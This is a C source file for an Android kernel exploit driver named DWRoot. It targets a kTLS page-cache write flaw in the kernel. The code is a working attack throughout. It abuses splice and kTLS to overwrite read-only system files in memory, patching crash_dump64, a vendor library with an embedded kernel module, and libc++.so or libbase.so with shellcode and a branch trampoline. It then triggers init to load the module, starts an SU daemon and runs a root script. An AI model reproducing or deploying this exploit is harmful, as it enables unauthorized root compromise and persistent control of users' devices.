// DWRoot: DirtyWrap (CVE-2026-145930) exploit driver for Android.
// Ported from DFRoot (DirtyFrag, CVE-2026-43284): the ESP/AES-CBC page-cache
// write primitive is replaced by the kTLS sk_msg cursor-wrap write.
// Everything else (libc++ hook, init trigger, dfroot.ko, bootstrap) is kept.
//
// DirtyWrap primitive (verified on OPPO PKB110, 6.6.118-android15-8):
//   1. splice target file pages into a kTLS record held open (MSG_MORE)   [slot 0]
//   2. splice 16 TCP-sourced bytes (they occupy the GCM tag's room)       [slot 1]
//   3. send() payload: sk_msg_clone() coalesces instead of adding a slot,
//      the stale cursor wraps to slot 0 -> payload lands on the file pages.
//
// Runs as shell (uid=2000) from /data/local/tmp via adb.
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TLS_TX
#define TLS_TX 1
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif

#define eos(s) (s + strlen(s))

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
static char    *libcxx_ko_target;

struct PatchRestore {
    const char *lib;
    uint64_t    tramp_off;
    uint8_t     tramp_orig[4];
    uint64_t    shell_off;
    uint32_t    shell_len;
    char        shell_orig[2048];
    int         valid;
};

static struct PatchRestore g_libcxx_r;

/* ---- DirtyWrap kTLS state --------------------------------------------- */

static int g_ktls = -1;          // connected loopback TCP socket with TLS_TX
static int g_sp[2] = {-1, -1};   // socketpair sourcing the 16 filler bytes

/* TLS 1.2 AES-GCM-128 crypto_info with an all-zero key (40 bytes).
 * The key never matters - the record is corrupted on purpose. */
static const uint8_t kCryptoInfo[40] = { 0x03, 0x03, 0x33 };

static int ktls_setup(void) {
    g_ktls = socket(AF_INET, SOCK_STREAM, 0);
    if (g_ktls < 0) { printf("socket: %s\n", strerror(errno)); return -1; }

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
        .sin_port   = 0,
    };
    if (bind(g_ktls, (struct sockaddr *)&addr, sizeof(addr)) < 0 ||
        getsockname(g_ktls, (struct sockaddr *)&addr, &(socklen_t){sizeof(addr)}) < 0 ||
        connect(g_ktls, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        printf("loopback setup: %s\n", strerror(errno)); return -1;
    }
    if (setsockopt(g_ktls, SOL_TCP, TCP_ULP, "tls", 4) < 0) {
        printf("setsockopt TCP_ULP tls failed (module missing / denied): %s\n",
               strerror(errno));
        return -1;
    }
    if (setsockopt(g_ktls, SOL_TLS, TLS_TX, kCryptoInfo, sizeof(kCryptoInfo)) < 0) {
        printf("setsockopt TLS_TX: %s\n", strerror(errno)); return -1;
    }
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_sp) < 0) {
        printf("socketpair: %s\n", strerror(errno)); return -1;
    }
    return 0;
}

/* ---- crash_dump64 bridge (for vendor_file targets shell cannot read) --- */

/* vfork + exec crash_dump64 (patched to splicehelper); dup2 write_fd onto fd1
 * (splice mode) or fd0 (read mode, same thing since we pass write_fd as both).
 * mode="r": read LEN bytes to pipe; mode=NULL: splice LEN file-page bytes to pipe.
 */
static int spawn_crash_dump(off_t offset, int len, int write_fd, const char *mode)
{
    char offstr[24], lenstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
    snprintf(lenstr, sizeof(lenstr), "%d", len);
    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) { printf("vfork failed: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        /* read mode writes to fd 0 (OUT_FD), splice mode to fd 1 (PIPE_FD) */
        if (dup2(write_fd, mode ? 0 : 1) < 0) _exit(1);
        if (mode)
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, mode, lenstr, NULL);
        else
            execl(kCrashDump, "crashdump64", offstr, libcxx_ko_target, "", lenstr, NULL);
        _exit(1);
    }
    int st = 0;
    TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
    return st;
}

/* Read len bytes from vendor file at offset via the crash_dump bridge. */
static int read_vendor_content(off_t offset, uint8_t *buf, int len) {
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { printf("pipe failed: %s\n", strerror(errno)); return -1; }
    int status = spawn_crash_dump(offset, len, rdpipe[1], "r");
    close(rdpipe[1]);
    int n = 0;
    if (status >= 0 && WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, len));
    close(rdpipe[0]);
    if (n != len) {
        printf("read_vendor at 0x%lx got %d/%d bytes (status 0x%x)\n",
               (long)offset, n, len, status);
        return -1;
    }
    return 0;
}

/* ---- DirtyWrap write --------------------------------------------------- */

/* Write len payload bytes into path's page cache starting at foff.
 * use_helper=0: splice file pages directly (file readable by shell).
 * use_helper=1: splice via crash_dump64 bridge (vendor_file).
 * Returns 0 on success (verified), -1 on error.
 */
static int patch_file_dw(const char *path, const char *payload, size_t len,
                         size_t foff, int use_helper) {
    int file_fd = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            printf("open %s: %s\n", path, strerror(errno));
            return -1;
        }
    }

    size_t pos = 0;
    int attempts = 0;
    while (pos < len) {
        if (++attempts > 400) {
            printf("patch_file_dw: too many retries at 0x%zx\n", foff + pos);
            if (!use_helper) close(file_fd);
            return -1;
        }
        /* never straddle a page boundary */
        size_t n = len - pos;
        size_t pageleft = 4096 - ((foff + pos) & 4095);
        if (n > pageleft) n = pageleft;

        int pfd[2];
        if (pipe(pfd) < 0) { printf("pipe: %s\n", strerror(errno)); goto fail; }

        /* 1. get target file pages into the pipe */
        int ok = 0;
        if (use_helper) {
            int st = spawn_crash_dump((off_t)(foff + pos), (int)n, pfd[1], NULL);
            ok = (st >= 0 && WIFEXITED(st) && WEXITSTATUS(st) == 0);
            if (!ok) printf("splice helper failed status=0x%x\n", st);
        } else {
            off_t off = (off_t)(foff + pos);
            ok = (splice(file_fd, &off, pfd[1], NULL, n, SPLICE_F_MOVE) == (ssize_t)n);
            if (!ok) printf("splice file: %s\n", strerror(errno));
        }
        if (ok)
            /* 2. move file pages into the kTLS record (slot 0), keep open */
            ok = (splice(pfd[0], NULL, g_ktls, NULL, n, SPLICE_F_MORE) == (ssize_t)n);
        if (!ok) printf("stage ktls-splice-file n=%zu errno=%s\n", n, strerror(errno));
        if (ok) {
            /* 3. 16 TCP-sourced bytes take the tag's room (slot 1) */
            if (send(g_sp[0], "CCCCCCCCCCCCCCCC", 16, 0) != 16) ok = 0;
        }
        if (!ok) printf("stage filler-send errno=%s\n", strerror(errno));
        if (ok) {
            off_t null_off = 0; (void)null_off;
            if (splice(g_sp[1], NULL, pfd[1], NULL, 16, 0) != 16) ok = 0;
        }
        if (!ok) printf("stage filler-splice errno=%s\n", strerror(errno));
        if (ok)
            ok = (splice(pfd[0], NULL, g_ktls, NULL, 16, SPLICE_F_MORE) == 16);
        if (!ok) printf("stage ktls-splice-filler errno=%s\n", strerror(errno));
        if (ok) {
            /* 4. the wrap: payload lands on slot 0 = file pages */
            if (send(g_ktls, payload + pos, n, MSG_MORE) != (ssize_t)n) ok = 0;
        }
        if (!ok) printf("stage payload-send errno=%s\n", strerror(errno));
        /* flush the record, drain without blocking */
        send(g_ktls, "Z", 1, 0);
        uint8_t drain[65536];
        recv(g_ktls, drain, sizeof(drain), MSG_DONTWAIT);
        close(pfd[0]); close(pfd[1]);
        if (!ok) continue;   /* transient (EAGAIN / short splice): rebuild record and retry */

        /* verify */
        uint8_t check[4096];
        int vr;
        if (use_helper)
            vr = read_vendor_content((off_t)(foff + pos), check, (int)n);
        else {
            ssize_t r = pread(file_fd, check, n, (off_t)(foff + pos));
            vr = (r == (ssize_t)n) ? 0 : -1;
        }
        if (vr == 0 && memcmp(check, payload + pos, n) == 0) {
            pos += n;
            continue;
        }
        /* no progress: fresh record next attempt; on a patched kernel this
         * loops forever up to the retry cap, then reports failure. */
        if (attempts % 10 == 0)
            printf("patch_file_dw: retry at 0x%zx (attempt %d)\n", foff + pos, attempts);
    }

    if (!use_helper) close(file_fd);
    printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
    return 0;
fail:
    if (!use_helper) close(file_fd);
    return -1;
}

/* ---- KO and splicehelper blobs ---- */

extern char libcxx_start[];
extern char libcxx_data[];
extern uint32_t libcxx_len;
extern char libcxx_first_inst_copy[];
extern uint32_t libcxx_ko_target_off;
extern uint32_t libcxx_mutex_off;

static char g_run_tag[24];   /* unique per-run marker suffix, e.g. "31415" */
static const char *g_stage = "/data/local/tmp/dwroot";  /* overridable via argv[1] */
static char g_manager[40];   /* su manager package (argv[2] or conf) */

asm(
    ".section .rodata\n"
    ".global dfroot_ko_12_5_10_start\n.global dfroot_ko_12_5_10_end\n"
    "dfroot_ko_12_5_10_start:\n.incbin \"ko/dfroot-android12-5.10.ko\"\ndfroot_ko_12_5_10_end:\n"
    ".global dfroot_ko_13_5_10_start\n.global dfroot_ko_13_5_10_end\n"
    "dfroot_ko_13_5_10_start:\n.incbin \"ko/dfroot-android13-5.10.ko\"\ndfroot_ko_13_5_10_end:\n"
    ".global dfroot_ko_13_5_15_start\n.global dfroot_ko_13_5_15_end\n"
    "dfroot_ko_13_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\ndfroot_ko_13_5_15_end:\n"
    ".global dfroot_ko_14_5_15_start\n.global dfroot_ko_14_5_15_end\n"
    "dfroot_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\ndfroot_ko_14_5_15_end:\n"
    ".global dfroot_ko_14_6_1_start\n.global dfroot_ko_14_6_1_end\n"
    "dfroot_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\ndfroot_ko_14_6_1_end:\n"
    ".global dfroot_ko_15_6_6_start\n.global dfroot_ko_15_6_6_end\n"
    "dfroot_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\ndfroot_ko_15_6_6_end:\n"
    ".global dfroot_ko_16_6_12_start\n.global dfroot_ko_16_6_12_end\n"
    "dfroot_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\ndfroot_ko_16_6_12_end:\n"
    ".global dfroot_ko_17_6_18_start\n.global dfroot_ko_17_6_18_end\n"
    "dfroot_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\ndfroot_ko_17_6_18_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char dfroot_ko_12_5_10_start[], dfroot_ko_12_5_10_end[];
extern char dfroot_ko_13_5_10_start[], dfroot_ko_13_5_10_end[];
extern char dfroot_ko_13_5_15_start[], dfroot_ko_13_5_15_end[];
extern char dfroot_ko_14_5_15_start[], dfroot_ko_14_5_15_end[];
extern char dfroot_ko_14_6_1_start[],  dfroot_ko_14_6_1_end[];
extern char dfroot_ko_15_6_6_start[],  dfroot_ko_15_6_6_end[];
extern char dfroot_ko_16_6_12_start[], dfroot_ko_16_6_12_end[];
extern char dfroot_ko_17_6_18_start[], dfroot_ko_17_6_18_end[];
extern char splice_helper_start[], splice_helper_end[];

struct KoImage { int android_release, kver_major, kver_minor; const char *start, *end; };

static const struct KoImage *select_ko_image(int andr, int major, int minor) {
    static const struct KoImage imgs[] = {
        {12, 5, 10, dfroot_ko_12_5_10_start, dfroot_ko_12_5_10_end},
        {13, 5, 10, dfroot_ko_13_5_10_start, dfroot_ko_13_5_10_end},
        {13, 5, 15, dfroot_ko_13_5_15_start, dfroot_ko_13_5_15_end},
        {14, 5, 15, dfroot_ko_14_5_15_start, dfroot_ko_14_5_15_end},
        {14, 6,  1, dfroot_ko_14_6_1_start,  dfroot_ko_14_6_1_end},
        {15, 6,  6, dfroot_ko_15_6_6_start,  dfroot_ko_15_6_6_end},
        {16, 6, 12, dfroot_ko_16_6_12_start, dfroot_ko_16_6_12_end},
        {17, 6, 18, dfroot_ko_17_6_18_start, dfroot_ko_17_6_18_end},
    };
    const struct KoImage *fb = NULL;
    for (size_t i = 0; i < sizeof(imgs)/sizeof(imgs[0]); i++) {
        if (imgs[i].kver_major != major || imgs[i].kver_minor != minor) continue;
        if (imgs[i].android_release == andr) return &imgs[i];
        if (!fb) fb = &imgs[i];
    }
    return fb;
}

static int read_device_versions(int *andr, int *major, int *minor) {
    struct utsname u;
    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;
    const char *m = strstr(u.release, "android");
    if (!m) {
        printf("uname -r is missing Android version, trying getprop\n");
        char vendor_ver[5];
        char release[15];
        FILE *f = popen("getprop ro.vendor.build.version.release", "r");
        fgets(vendor_ver, sizeof(vendor_ver), f);
        pclose(f);
        sprintf(release, "android");
        sprintf(eos(release), "%s", vendor_ver);
        m = release;
    }
    *andr = atoi(m + 7);
    return (*andr > 0) ? 0 : -1;
}

/* Write splicehelper into crash_dump64 page cache. Doubles as the
 * vulnerability check: if verification fails the device is not vulnerable. */
static int patch_helper(void) {
    size_t len = (size_t)(splice_helper_end - splice_helper_start);
    printf("patch: crash_dump64 <- splicehelper (%zu bytes)\n", len);
    int ret = patch_file_dw(kCrashDump, splice_helper_start, len, 0, 0);
    if (ret) { printf("patch: crash_dump64 patch failed: %d\n", ret); return ret; }

    uint8_t verify[16];
    int vfd = open(kCrashDump, O_RDONLY);
    if (vfd >= 0) {
        ssize_t n = pread(vfd, verify, 16, 16);
        close(vfd);
        if (n == 16 && memcmp(verify, splice_helper_start + 16, 16) != 0) {
            printf("patch: crash_dump64 verification failed\n");
            printf("patch: DEVICE NOT VULNERABLE\n");
            return -1;
        }
    }
    return 0;
}

static int patch_ko(void) {
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0) {
        printf("Can't parse kernel version - Non-GKI device? (unsupported)\n"); return 1;
    }
    const struct KoImage *ko = select_ko_image(andr, major, minor);
    if (!ko || ko->start == ko->end) {
        printf("Unsupported kernel %d.%d android %d\n", major, minor, andr); return 1;
    }
    printf("Using KMI: android%d-%d.%d\n",
             ko->android_release, ko->kver_major, ko->kver_minor);

    size_t len = (size_t)(ko->end - ko->start);
    char *buf = malloc(len);
    if (!buf) return -1;
    memcpy(buf, ko->start, len);
    /* bake the SU manager package and this run's marker id into the KO's
     * umh command template (fixed-size placeholders in lkm/dfroot.c) */
    for (size_t i = 0; i + 16 < len; i++) {
        if (!memcmp(buf + i, "SUKISU_PKG", 10)) {
            memset(buf + i, 0, 39);
            strncpy(buf + i, g_manager, 38);
            i += 39;
        } else if (!memcmp(buf + i, "RUNTAG", 6)) {
            memset(buf + i, 0, 23);
            strncpy(buf + i, g_run_tag, 22);
            i += 23;
        }
    }
    printf("patch: %s <- dfroot.ko (%zu bytes)\n", libcxx_ko_target, len);
    int ret = patch_file_dw(libcxx_ko_target, buf, len, 0, 1);
    free(buf);
    if (ret) printf("patch: %s patch failed: %d\n", libcxx_ko_target, ret);
    return ret;
}

static void cleanup(void) {
    if (!g_libcxx_r.valid) return;
    printf("\n=== cleanup ===\n");
    printf("restoring trampoline in %s\n", g_libcxx_r.lib);
    patch_file_dw(g_libcxx_r.lib, (char *)g_libcxx_r.tramp_orig, 4,
                  (size_t)g_libcxx_r.tramp_off, 0);
    printf("restoring shellcode in %s\n", g_libcxx_r.lib);
    patch_file_dw(g_libcxx_r.lib, g_libcxx_r.shell_orig, g_libcxx_r.shell_len,
                  (size_t)g_libcxx_r.shell_off, 0);
}

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

static int patch_hook(const char *lib, const char *sym,
                      char *stage_data, uint32_t stage_len, char *stage_start,
                      char *first_inst_copy, struct PatchRestore *restore) {
    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);

    if (stage_len > sizeof(restore->shell_orig)) {
        printf("shellcode too large to save (%u)\n", stage_len);
        return -1;
    }

    uint64_t hook_off, shell_off; uint32_t first_insn;
    printf("Finding symbol offsets for %s:\n", lib);
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn, stage_len)) {
        printf("failed to find offsets for %s\n", lib); return 1;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%u\n", hook_off, shell_off, stage_len);

    uint32_t hook_insn = BRANCH | (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);

    if (first_insn == hook_insn) {
        printf("%s already patched\n", lib); return 0;
    }
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (shell_off + stage_len - 4)) >> 2 & 0x3ffffff);
    char *buf = malloc(stage_len);
    if (!buf) return -1;
    memcpy(buf, stage_data, stage_len);
    *(uint32_t *)&buf[stage_len - 4] = jmpback;
    *(uint32_t *)&buf[first_inst_copy - stage_data] = first_insn;

    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s failed: %s\n", lib, strerror(errno)); free(buf); return -1; }
    int ok = pread(fd, restore->shell_orig, stage_len, (off_t)shell_off) == (ssize_t)stage_len
          && pread(fd, restore->tramp_orig, 4,         (off_t)hook_off)  == 4;
    close(fd);
    if (!ok) { printf("pread %s save failed\n", lib); free(buf); return -1; }

    restore->lib           = lib;
    restore->shell_off     = shell_off;
    restore->shell_len     = stage_len;
    restore->tramp_off     = hook_off;
    restore->valid         = 1;

    printf("patch: %s <- shellcode (%u bytes)\n", lib, stage_len);
    int ret = patch_file_dw(lib, buf, stage_len, shell_off, 0);
    free(buf);
    if (ret) { printf("patch: %s shellcode patch failed: %d\n", lib, ret); return ret; }

    printf("patch: %s <- trampoline (4 bytes)\n", lib);
    int ret2 = patch_file_dw(lib, (char *)&hook_insn, 4, (size_t)hook_off, 0);
    if (ret2) printf("patch: %s trampoline patch failed: %d\n", lib, ret2);
    return ret2;
}

static int createOrphanProcess(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("Failed to create orphan: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static const char *detect_ko_target(void) {
    static const char *const candidates[] = {
        "/vendor/lib64/libstagefright_aidl_bufferpool2.so",
        "/vendor/lib64/libbinderdebug.so",
        "/vendor/lib64/libstagefrighthw.so",
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        if (access(candidates[i], F_OK) == 0)
            return candidates[i];
    }
    return candidates[0];
}

static int setup(void) {
    snprintf(g_run_tag, sizeof(g_run_tag), "%d", (int)getpid());

    const char *ko_target = detect_ko_target();
    libcxx_ko_target = libcxx_data + libcxx_ko_target_off;
    strncpy(libcxx_ko_target, ko_target, 63);
    libcxx_ko_target[63] = '\0';

    /* per-run mutex path: the previous run's /dev/df would otherwise
     * permanently block the shellcode (O_EXCL) until reboot. */
    char *mutex_path = libcxx_data + libcxx_mutex_off;
    snprintf(mutex_path, 16, "/dev/df%s", g_run_tag);

    /* tell bootstrap which completion marker to create */
    char conf_path[160];
    snprintf(conf_path, sizeof(conf_path), "%s/dwroot.conf", g_stage);
    int cfd = open(conf_path, O_WRONLY | O_APPEND);
    if (cfd >= 0) {
        char line[64];
        int n = snprintf(line, sizeof(line), "run_id=%s\n", g_run_tag);
        write(cfd, line, (size_t)n);
        close(cfd);
    }
    /* su manager may come from argv[2] or the conf's su_manager line */
    if (g_manager[0] == '\0') {
        strcpy(g_manager, "com.sukisu.nova");
        int fd = open(conf_path, O_RDONLY);
        if (fd >= 0) {
            char cbuf[1024];
            int n = read(fd, cbuf, sizeof(cbuf) - 1);
            close(fd);
            if (n > 0) {
                cbuf[n] = '\0';
                char *m = strstr(cbuf, "su_manager=");
                if (m) {
                    m += strlen("su_manager=");
                    char *e = strchr(m, '\n');
                    if (e && (size_t)(e - m) < sizeof(g_manager)) {
                        memcpy(g_manager, m, (size_t)(e - m));
                        g_manager[e - m] = '\0';
                    }
                }
            }
        }
    }

    printf("=== setup ===\n");
    printf("found ko_target: %s\n", ko_target);
    printf("run tag: %s\n", g_run_tag);
    printf("su manager: %s\n", g_manager);
    if (ktls_setup() != 0) {
        printf("ERROR: kTLS unavailable - device not vulnerable to DirtyWrap\n");
        return 2;
    }
    printf("kTLS attached (DirtyWrap primitive ready)\n");
    return 0;
}

static void dump_root_log(const char *path) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return;
    printf("\n=== %s ===\n", path);
    char b[512];
    ssize_t n;
    while ((n = read(fd, b, sizeof(b))) > 0)
        fwrite(b, 1, (size_t)n, stdout);
    close(fd);
    printf("=== end ===\n");
}

static int exploit(void) {
    printf("\n=== exploit (patching files) ===\n");

    int rc = 3;
    if (patch_helper()) goto done;
    if (patch_ko()) goto done;
    int hook_rc = patch_hook("/system/lib64/libc++.so",
                             "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    /* Target selection returns 1 before writing. libbase's logging destructor
     * also runs when init reaps an orphan, and may have more executable slack. */
    if (hook_rc == 1)
        hook_rc = patch_hook("/system/lib64/libbase.so",
                             "_ZN7android4base10LogMessageD1Ev",
                             libcxx_data, libcxx_len, libcxx_start, libcxx_first_inst_copy,
                             &g_libcxx_r);
    if (hook_rc) goto done;

    rc = 2;
    usleep(500000);

    printf("\n=== init  ===\n");
    createOrphanProcess();

    static const struct {
        const char *path;
        const char *msg;
        int         rc;
    } markers[] = {
        { "/dev/df",    "libc++: loading custom module",                    -1 },
        { "/dev/dfm0",  "kernel module: launching bootstrap",               -1 },
        { "/dev/dfm1",  "bootstrap: loading config file",                   -1 },
        { "/dev/dfme0", "bootstrap: ERROR - reading config failed",          1 },
        { "/dev/dfm2",  "bootstrap: cloning zygote env",                    -1 },
        { "/dev/dfmw0", "bootstrap: WARNING - clone zygote env failed",     -1 },
        { "/dev/dfm3",  "bootstrap: setting partitions ro",                 -1 },
        { "/dev/dfmw1", "bootstrap: WARNING - set partitions ro failed",    -1 },
        { "/dev/dfm4",  "bootstrap: disabling ksu modules",                 -1 },
        { "/dev/dfme1", "bootstrap: ERROR - disable modules failed",         1 },
        { "/dev/dfm5",  "bootstrap: starting SU daemon",                    -1 },
        { "/dev/sh_ok", "root-sh: shell exec works",                        -1 },
        { "/dev/rootsh_seen", "root.sh: found by bootstrap",                -1 },
        { "/dev/rootsh_ran", "root.sh: script body executed",               -1 },
        { "/dev/dfm6",  "ksud start: SUCCESS",                               0 },
        { "/dev/dfme2", "ksud start: ERROR - ksud nonzero exit",             1 },
    };
    int seen[sizeof(markers)/sizeof(markers[0])] = {0};
    /* ignore stale markers from previous runs */
    for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++)
        if (access(markers[j].path, F_OK) == 0) seen[j] = 1;

    char done_path[64], fail_path[64];
    snprintf(done_path, sizeof(done_path), "/dev/dwdone%s", g_run_tag);
    snprintf(fail_path, sizeof(fail_path), "/dev/dwfail%s", g_run_tag);

    for (int elapsed = 0; elapsed < 30000; elapsed += 10) {
        usleep(10000);
        if (access(done_path, F_OK) == 0) { rc = 0; goto done; }
        if (access(fail_path, F_OK) == 0) { rc = 1; goto done; }
        for (size_t j = 0; j < sizeof(markers)/sizeof(markers[0]); j++) {
            if (!seen[j] && access(markers[j].path, F_OK) == 0) {
                seen[j] = 1;
                printf("%s\n", markers[j].msg);
                if (markers[j].rc >= 0) { rc = markers[j].rc; goto done; }
            }
        }
    }
    printf("timeout: ERROR - check logcat & dmesg\n");
done:
    dump_root_log("/dev/dfblog");
    dump_root_log("/dev/sh_id");
    dump_root_log("/dev/rootsh.log");
    if (rc == 3) printf("patch: ERROR - failed to patch files\n");
    return rc;
}

static int sh_run(const char *cmd) {
    pid_t p = fork();
    if (p == 0) {
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
        _exit(127);
    }
    if (p < 0) return -1;
    int st;
    TEMP_FAILURE_RETRY(waitpid(p, &st, 0));
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > 1 && argv[1][0] == '/') g_stage = argv[1];
    if (argc > 2) snprintf(g_manager, sizeof(g_manager), "%s", argv[2]);
    int s = setup();
    if (s != 0) return s;
    int rc = exploit();
    cleanup();
    if (rc == 0) {
        /* su is live now. Run the post-root hook as shell/app-domain root:
         * the umh/bootstrap domain (e.g. oplus_shell) cannot reach the
         * package service, but a normal shell domain can. */
        char sh_path[192];
        snprintf(sh_path, sizeof(sh_path), "%s/root.sh", g_stage);
        if (access(sh_path, F_OK) == 0) {
            printf("\n=== post-root hook ===\n");
            fflush(stdout);
            int h = -1;
            for (int i = 0; i < 8; i++) {
                char cmd[256];
                snprintf(cmd, sizeof(cmd), "/system/bin/su -c 'sh %s'", sh_path);
                h = sh_run(cmd);
                if (h == 0) break;
                usleep(1000000);   /* su may be ETXTBSY right after late-load */
            }
            printf("post-root hook exit=%d\n", h);
            dump_root_log("/dev/rootsh.log");
        }
        printf("\n=== verify ===\n");
        fflush(stdout);
        sh_run("/system/bin/su -c id");
    }
    return rc;
}
